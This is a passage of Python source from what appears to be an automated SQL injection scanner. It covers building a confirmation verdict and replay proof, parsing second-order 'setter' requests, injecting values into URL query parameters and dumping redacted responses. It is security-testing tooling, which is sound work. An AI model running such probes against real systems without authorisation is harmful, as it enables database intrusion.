            "setter_cookie_names": setter_cookie_names,
            "reader_cookie_names": reader_cookie_names,
            "timing_attempted": timing_attempted,
            "captured": True,
            "answers": answers,
            "status": last_status,
            "diff": diff,
            "request_ref": request_ref,
            "response_ref": response_ref,
        }
        verdict = (
            f"SQL INJECTION CONFIRMED ({signal_type} signal, variant {variant_used}"
            + (f", {engine}" if engine else "")
            + ")"
            if confirmed
            else "no injectability proven (no reproducible differential, no SQL error signature)"
        )
        who = str(identity) if identity else None
        stored = [("setter", setters[injected])] if injected in setters else []
        proof = build_proof(
            "sql_second_order" if second_order else f"sql_{signal_type}",
            [Sent(role, r, who) for role, r in [("baseline", r_base), *stored, *sent]],
            param=InjectedParam(param, param_location(method, json_body), injected)
            if setter is None
            else InjectedParam(setter["param"], param_location(setter["method"], False), injected),
            expect=expect,
        ) if confirmed else None
        summary, truncated = cap_summary(
            redact_observation_text(f"sqli_probe {url} [{param}]: {verdict}\n{diff}"), ctx
        )
        return ToolResult(
            tool=self.name, summary=summary, facts=facts, raw_ref=response_ref,
            truncated=truncated, replay=proof,
        )


def _fmt_seconds(n: float) -> str:
    """Format the sleep argument: an int when whole (``SLEEP(2)``), else a short float."""
    return str(int(n)) if float(n).is_integer() else f"{n:g}"


def _parse_setter(raw: object) -> dict[str, Any] | None:
    """Parse the optional second-order ``setter`` arg into a normalised dict, or None.

    A valid setter has a non-empty ``url`` and ``param``; ``method`` defaults to POST (it is a
    state WRITE); ``extra_params`` are co-required fields. Absent/malformed ⇒ None ⇒ the probe
    stays single-request (backward compatible).
    """
    if not isinstance(raw, dict):
        return None
    url = raw.get("url")
    sparam = raw.get("param")
    if not url or not sparam:
        return None
    sextra_raw = raw.get("extra_params") or {}
    sextra = (
        {str(k): str(v) for k, v in sextra_raw.items()}
        if isinstance(sextra_raw, dict)
        else {}
    )
    sextra.pop(str(sparam), None)  # the injected param wins and is sent exactly once
    return {
        "url": str(url),
        "param": str(sparam),
        "method": str(raw.get("method", "POST")).upper(),
        "extra": sextra,
    }


def _inject_url(url: str, param: str, value: str, extra: dict[str, str]) -> str:
    """Return ``url`` with query ``param`` set to ``value`` plus any co-required ``extra``."""
    parts = urlsplit(url)
    drop = {param, *extra}
    kept = [(k, v) for k, v in _parse_query(parts.query) if k not in drop]
    kept.extend(extra.items())
    kept.append((param, value))
    query = urlencode(kept, quote_via=quote)
    return urlunsplit((parts.scheme, parts.netloc, parts.path, query, parts.fragment))


def _parse_query(query: str) -> list[tuple[str, str]]:
    from urllib.parse import parse_qsl

    return parse_qsl(query, keep_blank_values=True)


def _body_text(resp: HttpResponse) -> str:
    return resp.body.decode("utf-8", errors="replace")


def _dump(
    label: str, method: str, url: str, param: str, value: str,
    extra: dict[str, str], resp: HttpResponse,
) -> str:
    head = f"# {label}: {method} {url} [{param}] -> {resp.status} {resp.reason}\n"
    head += f"injected-value: {value!r}\n"
    if extra:
        head += f"co-fields: {extra!r}\n"
    head += "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
    return redact_observation_text(f"{head}\n\n{_body_text(resp)}")


__all__: Sequence[str] = (
    "SqliProbe",
    "SqlVariant",
    "SqlWideningVariant",
    "build_variants",
    "build_widening_variants",
    "boolean_trial",
    "widening_trial",
    "error_signal",
    "error_signature",
    "similar",
    "timing_signal",
)
